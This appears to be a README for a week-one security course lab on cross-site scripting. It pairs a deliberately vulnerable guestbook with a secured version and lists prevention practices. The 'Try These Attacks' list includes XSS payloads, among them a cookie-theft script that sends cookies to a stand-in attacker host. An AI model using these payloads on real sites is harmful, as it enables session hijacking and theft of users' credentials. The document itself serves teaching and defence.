# Week 1: Cross-Site Scripting (XSS)

## Overview

This week demonstrates Cross-Site Scripting (XSS) vulnerabilities and how to prevent them through proper input validation and output encoding.

## What is XSS?

Cross-Site Scripting (XSS) is a security vulnerability that allows attackers to inject malicious scripts into web pages viewed by other users. When the victim's browser executes the malicious script, it runs with the privileges of the web application, potentially allowing the attacker to:

- Steal session cookies
- Capture user credentials
- Deface websites
- Redirect users to malicious sites
- Perform actions on behalf of the user

## Exercises

### 1. Vulnerable Application

A simple guestbook application that **incorrectly** handles user input, making it vulnerable to XSS attacks.

**Location**: `vulnerable/`

**To Run**:

```bash
cd vulnerable
docker-compose up
```

**Access**: http://localhost:3000

**Try These Attacks**:

- Basic alert: `<script>alert('XSS')</script>`
- Cookie theft: `<script>document.write('<img src="http://attacker.com/steal?cookie=' + document.cookie + '">')</script>`
- Event handler: `<img src=x onerror="alert('XSS')">`
- Link injection: `<a href="javascript:alert('XSS')">Click me</a>`

**To Stop**:

```bash
docker-compose down
```

### 2. Secure Application

The same guestbook application with proper input validation and output encoding to prevent XSS attacks.

**Location**: `secure/`

**To Run**:

```bash
cd secure
docker-compose up
```

**Access**: http://localhost:3001

**Try the Same Attacks**: Notice how the application safely displays the input as text without executing any scripts.

**To Stop**:

```bash
docker-compose down
```

## Key Differences

### Vulnerable Version

- Directly inserts user input into HTML without sanitization
- No output encoding
- No input validation

### Secure Version

- HTML-encodes all user input before displaying
- Validates input on the server side
- Uses Content Security Policy (CSP) headers
- Implements proper escaping for different contexts

## Best Practices to Prevent XSS

1. **Always encode output**: Escape HTML, JavaScript, CSS, and URL contexts appropriately
2. **Validate input**: Implement allowlists for expected input patterns
3. **Use CSP headers**: Restrict which scripts can execute
4. **HTTPOnly cookies**: Prevent JavaScript access to sensitive cookies
5. **Use modern frameworks**: Many frameworks provide automatic escaping
6. **Principle of least privilege**: Don't trust any user input
